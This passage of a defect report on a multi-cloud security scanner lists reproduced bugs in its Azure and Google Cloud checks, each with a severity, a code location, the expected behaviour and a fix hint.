*Expected:* The severity each Azure CheckDef declares is used: here an unassessed penalty of 112.5 at the scanner's own weights, a worst-case score lowered accordingly, the AZ-PATH checks named as the largest gaps, and no claim that the checks have no declared severity.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Pass a severity map for the scan's provider into qualify(), e.g. aws_checkdef.severities(provider) merged with CHECK_SEVERITY, chosen in serialize_scanner from the scope's provider.

**#69 · MEDIUM · REPRODUCED.** AZ-RBAC-05 counts only Owner assignments made exactly at the subscription, so inherited owners are invisible to it.
`engine/azure_cis.py:1231`

_owners() keeps role assignments whose scope equals /subscriptions/<id>. Input 1: two Owners at the subscription plus eight Owners assigned at its management group (mg-root is in the snapshot's ancestors chain). The result is PASS '2 principal(s) hold Owner at the subscription', although ten principals are Owner of it. Input 2: no direct Owner and nine Owners at tenant root '/'. The result is FAIL '0 principal(s) hold Owner', and the remediation it carries is 'az role assignment create ... --role Owner', which tells the operator to add owners to a subscription that already has nine. The access graph in the same scan treats a management-group or root assignment as covering the subscription (azure_graph._covers), so the two parts of one report disagree about who owns it.

*Expected:* Owners are counted over every assignment that covers the subscription (subscription, ancestor management groups, root), as azure_graph._covers does: FAIL with 10 in the first case and 9 in the second. Failing that, the message must say inherited assignments are not counted.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Replace the scope equality with azure_graph._covers(scope, sub, snap.ancestors.get(sub, [])) and report direct and inherited counts separately in the message.

**#70 · LOW · REPRODUCED.** An NSG FAIL names every any-source Allow rule of the protocol as the cause, including rules that do not open the port.
`engine/azure_cis.py:820`

nsg_check() builds the 'by <rules>' list from every inbound Allow rule of the protocol with an internet source, without testing the rule's ports. Input: one NSG with three any-source rules, allow-https (443), allow-rdp (3389) and allow-ssh (22). AZ-NSG-01 says SSH is opened by all three, AZ-NSG-02 says RDP is opened by all three, AZ-NSG-04 says HTTPS is opened by all three. The committed exposed estate shows the same: 'RDP open to the internet (tcp/3389) by ssh-anywhere, rdp-range'. The remediation is 'az network nsg rule update --name <RULE>', so the operator is pointed at rules that are not the cause.

*Expected:* Only the rules whose destination ports include the port in question are named: AZ-NSG-01 by allow-ssh, AZ-NSG-02 by allow-rdp, AZ-NSG-04 by allow-https.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In the naming loop, keep a rule only when one of its destinationPortRange(s) (through azure_graph._ports) overlaps an open port being reported.

**#71 · LOW · REPRODUCED.** AZ-ENT-07 passes an app secret whose start or end date Graph did not report.
`engine/azure_entra.py:373`

long_lived_secrets() flags a credential only when both startDateTime and endDateTime parse; otherwise the credential is skipped silently. Input: one app registration with a single client secret that has startDateTime null and endDateTime 2099-01-01, or endDateTime null. The result is PASS 'No client secret on the 1 app registration(s) is valid for more than 365 days'. The same secret with both dates present is FAIL (28855 days). The module's own rule is that an unreported property is a WARN, never a PASS, and this function also feeds AZ-PATH-03's 'long-lived secret' takeover route.

*Expected:* A secret whose validity cannot be computed is WARN 'NOT EVALUATED - Graph did not report the secret's start/end date'. A secret with an end date and no start date can still be judged against the collection time.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Return the undated credentials separately from long_lived_secrets and emit a WARN row for each in _secrets; treat them as undetermined in the path #3 takeover test.

### Google Cloud

**#72 · HIGH · REPRODUCED.** A project- or folder-scoped GCP scan passes GCP-PATH-01 while the IAM policies above the scope, where the admin grant sits, were never read, and says coverage is complete.
`engine/gcp_graph.py:2145`

An internet-exposed VM (tcp/22 open to 0.0.0.0/0) runs as app-sa. The snapshot holds only the project's own IAM policy, which is all a listing under projects/N or folders/N contains; the organization policy that makes app-sa roles/owner is above the scope. GCP-PATH-01 returns PASS, no caveat mentions the unread ancestors, and coverage.complete is True. The same estate scanned at the organization gives a CRITICAL FAIL. The snapshot already records the project's ancestors (snap.ancestors), so the scan can tell that no IAM record exists for them. The only scope caveat is written for non-project scopes and talks about invisible projects (engine/gcp_inventory.py:338).

*Expected:* Where an ancestor in snap.ancestors has no resource_manager_iam record, the path checks that depend on inherited bindings (PATH-01/02/03/05/06) should be WARN "not established", or at least carry a caveat and a coverage gap. Organization policies already get this treatment ("set nowhere visible" is a WARN).

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In gcp_graph.build, compare each project's snap.ancestors with the hierarchy nodes that have an IAM record. Mark identities in projects with an unread ancestor as b.unknown ("IAM policy of folders/N / organizations/N is above the scanned scope") so _routes_rows emits WARN, and add a snapshot caveat. The same applies to hierarchical firewall policies held above the scope.

**#73 · HIGH · REPRODUCED.** GCP-PATH-04 passes with "No bucket or dataset is readable by anyone" for a classified bucket that allUsers can read through a custom role, while GCP-STG-01 fails the same bucket in the same scan.
`engine/gcp_graph.py:1290`

Bucket acme-pii is labelled data_classification=restricted and public access prevention is not enforced. allUsers is bound to custom role projects/acme-prod/roles/publicReader (storage.objects.get, storage.objects.list); the role record is in the snapshot. bucket_public only recognises the fixed predefined set _BUCKET_READ, so the bucket is not treated as public: GCP-PATH-04 is PASS, there are 0 attack paths, and GCP-STG-01 is FAIL on the same bucket. With roles/storage.objectViewer in place of the custom role, PATH-04 is a CRITICAL FAIL. A custom get-only role for allUsers is a common way to publish objects without listing. The same fixed-set pattern decides public invokers (_INVOKER) for GCP-PATH-03.

*Expected:* GCP-PATH-04 FAIL (CRITICAL) for the custom role, decided from includedPermissions as custom roles already are for identities (PERMISSION_CAPS). For a role whose permissions are not in hand, WARN. Never a PASS that contradicts GCP-STG-01.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In _public_read_binding, resolve a public member's role through role_caps(role, customs) (READ_OBJECTS for buckets, the invoke permission for Cloud Run and Functions). Treat an undecided role as undetermined (WARN on PATH-04/03), not as not public.

**#74 · MEDIUM · REPRODUCED.** GCP-PATH-01 passes with "its service account reaches no project admin" when the project's owner is a Google group whose membership was never read; the limitation is stated only in the roadmap.
`engine/gcp_graph.py:2145`

An internet-exposed VM runs as app-sa (logWriter only). The project policy binds roles/owner to group:workload-admins@acme.com. Service accounts are commonly group members, and Cloud Asset Inventory does not state membership. The scan returns GCP-PATH-01 PASS. No caveat and no row mentions groups, and coverage.complete is True. docs/MULTICLOUD_ROADMAP.md lines 807 and 1021 list "group expansion" as not drawn, "stated and not approximated", but the output states nothing. Contrast: an undecided predefined role already yields WARN "NOT EVALUATED" on the same check.

*Expected:* Where a group (or domain) principal holds an admin-capable role over the workload's project, the row should be WARN "not established: membership of group X is not read", or the scan should carry a caveat naming the groups that hold admin capabilities. It should not be an unqualified PASS.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* When building identity edges, record every group:/domain: member whose role_caps include ADMIN, IMPERSONATE, KEY or ACT_AS over a project. In _routes_rows, downgrade the summary PASS for workloads in that project to WARN naming the group, or emit one caveat per such group.

**#75 · MEDIUM · CONFIRMED.** GCP-SQL-20 (cited as CIS-GCP 6.3.3, "user connections set to a non-limiting value") fails the non-limiting default and passes an instance limited to one connection.
`engine/gcp_checks_data.py:1089`

_SQL_FLAGS["GCP-SQL-20"] is ("SQLSERVER", "user connections", None), and want=None means "PASS if the flag is set to anything, FAIL if unset". A SQL Server instance that never set the flag (the engine default, 0 = unlimited, which is the state the CIS recommendation asks for) is FAIL "user connections not set". An instance with user connections=1 is PASS. engine/gcp_cis_map.py line 254 titles 6.3.3 "SQL Server user connections set to a non-limiting value" and marks it COVERED by this check. The generated risk text is also garbled ("does not set the database flag 'user connections' to set to a value"), and the remediation is "--database-flags=user_connections=<VALUE>", which is not the flag's name. tests/test_gcp_checks.py:101 pins only that a set value (100) passes.

*Expected:* PASS when the flag is unset or "0" (non-limiting); FAIL when it is set to a limiting value. Remediation naming the real flag ("user connections") with value 0.

*Verification:* Checked directly: the flag's wanted value is None, and the generated risk text reads 'to set to a value'.

*Fix hint:* Give GCP-SQL-20 its own verdict: value is None or value == "0" -> PASS, anything else FAIL "user connections=N limits connections". Fix the generated risk and remediation strings for this row.

**#76 · MEDIUM · REPRODUCED.** GCP-PATH-05 passes with "an attribute condition pins the issuer's tenant" for any non-empty attribute condition, including ones that pin nothing.
`engine/gcp_graph.py:1420`

A GitHub Actions provider (token.actions.githubusercontent.com) whose pool is bound, whole-pool, to a project-owner service account. With no attributeCondition the row is a CRITICAL FAIL. With attributeCondition "true", "assertion.ref=='refs/heads/main'" (any repository of any GitHub tenant has a main branch) or "assertion.repository_owner != ''", wif_admits_anyone returns PASS and the message asserts the condition pins the tenant. The condition's content is never evaluated. The gate decoy p5_condition only pins that a real tenant pin (repository_owner=='acme') is not a FAIL.

*Expected:* PASS only where the condition is recognised as constraining a tenant claim (repository_owner, repository, namespace_path and similar, compared by equality or prefix to a literal). Any other condition should be WARN "attribute condition not evaluated; whether it pins the tenant is not established". The message must not claim a fact that was not checked.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In wif_admits_anyone, return a third state for a condition that does not match a small allowlist of tenant-pinning forms. Route it to b.unknown so PATH-05 is WARN, and word the PASS "carries an attribute condition on <claim>" rather than "pins the issuer's tenant".

**#77 · MEDIUM · REPRODUCED.** The GCP finding catalog the hub stores takes a check's severity and status from its first FAIL/WARN row, so a CRITICAL check with a FAIL is listed as LOW / WARN.
`engine/gcp_checks.py:140`

GcpScan._build_finding_catalog sets "severity": r.severity and "status": r.status once, from the first FAIL or WARN row of a check. A WARN row is rendered LOW by _result, so when a WARN precedes a FAIL the entry is catalogued LOW / WARN and sorted into the LOW tail. In the exposed fixture estate, through the plugin and hub.cnapp_service.serialize_scanner, GCP-PATH-04 (declared CRITICAL, FAIL on bucket acme-leak) is catalogued severity=LOW status=WARN at position 307 of 380. GCP-VM-27 (HIGH, FAIL on rogue-tpl) is also LOW / WARN. 26 checks with FAIL rows are affected in that estate. This is the list /scopes/{uid}/catalog serves for a non-AWS scope (PlatformService.scope_catalog). tests/test_gcp_checks.py:243 exercises the builder but not this ordering.

*Expected:* A catalog entry with any FAIL row should carry status FAIL and the check's declared severity, whatever the row order. LOW / WARN only when every row is a WARN.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* When a later row is FAIL, upgrade the entry: e["status"] = "FAIL"; e["severity"] = DEFS[cid].severity. engine/azure_checks.py line 547 has the identical builder.

**#78 · MEDIUM · REPRODUCED.** A Security Command Center finding that Google later reports INACTIVE or MUTED stays an open incident; the update is accepted and silently discarded.
`engine/gcp_cdr.py:91`

Posting an ACTIVE finding on exposed instance bastion-1 to PlatformService.ingest_detection(source="scc") creates an incident with priority 90. Posting the same finding name again with state=INACTIVE, or with mute=MUTED (what the continuous export publishes when the finding is resolved or muted), returns accepted=1, normalized=0, notes=[]. normalize_scc returns None, the hub skips it (hub/cnapp_service.py:4008), and the stored row is untouched. The incident is still listed, and still listed after refresh_detection_escalation. The store has an archived column but only upsert and list methods; nothing sets it.

*Expected:* An INACTIVE or MUTED update for a stored detection should close or archive it so it leaves the incident list, or at minimum the response should carry a note that N state-change events were ignored. A resolved threat should not remain a ranked incident indefinitely.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Have normalize_scc return a Detection flagged archived for INACTIVE/MUTED findings (or a separate close signal). In ingest_detection, upsert archived=1 and incident=0 for an id already stored, and exclude archived rows from list_incidents.

**#79 · MEDIUM · REPRODUCED.** GCP-VULN-01 and GCP-VULN-02 pass with "0 installed-package CVE(s)" for an instance whose OS the hub's vulnerability bundle holds no advisories for.
`engine/gcp_osvuln.py:379`

The instance has a VM Manager OS inventory and no vulnerability report, so the own OSV match is the only CVE source. assess() sets own_matched = parsed.matchable, which is true whenever the OS maps to an ecosystem string and has packages, regardless of whether the feed holds any record for that ecosystem. With the plugin harness's own bundle (advisories for debian:12 only), CentOS 7, RHEL 9.3 and Ubuntu 22.04 instances carrying openssl 1.0.0-1 all get PASS on VULN-01 and VULN-02. The only caveat is the binary/source package-name limitation. This is the same class as the R-19 case the module already guards (inventory with no bundle is WARN "not established"), reached through a bundle that lacks the OS. It also covers any distro the bundle's sources publish nothing for.

*Expected:* Where the feed holds zero advisories for the instance's ecosystem, cves_established should be false: WARN "installed-package CVEs not established: the bundle carries no advisories for <ecosystem>", plus a caveat. Not a PASS over zero CVEs.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Set own_matched only when the feed has at least one record for aws_sidescan._eco_key(parsed.os.ecosystem) (add an OSVFeed.has_ecosystem). Otherwise append a note naming the ecosystem and leave cves_established false.

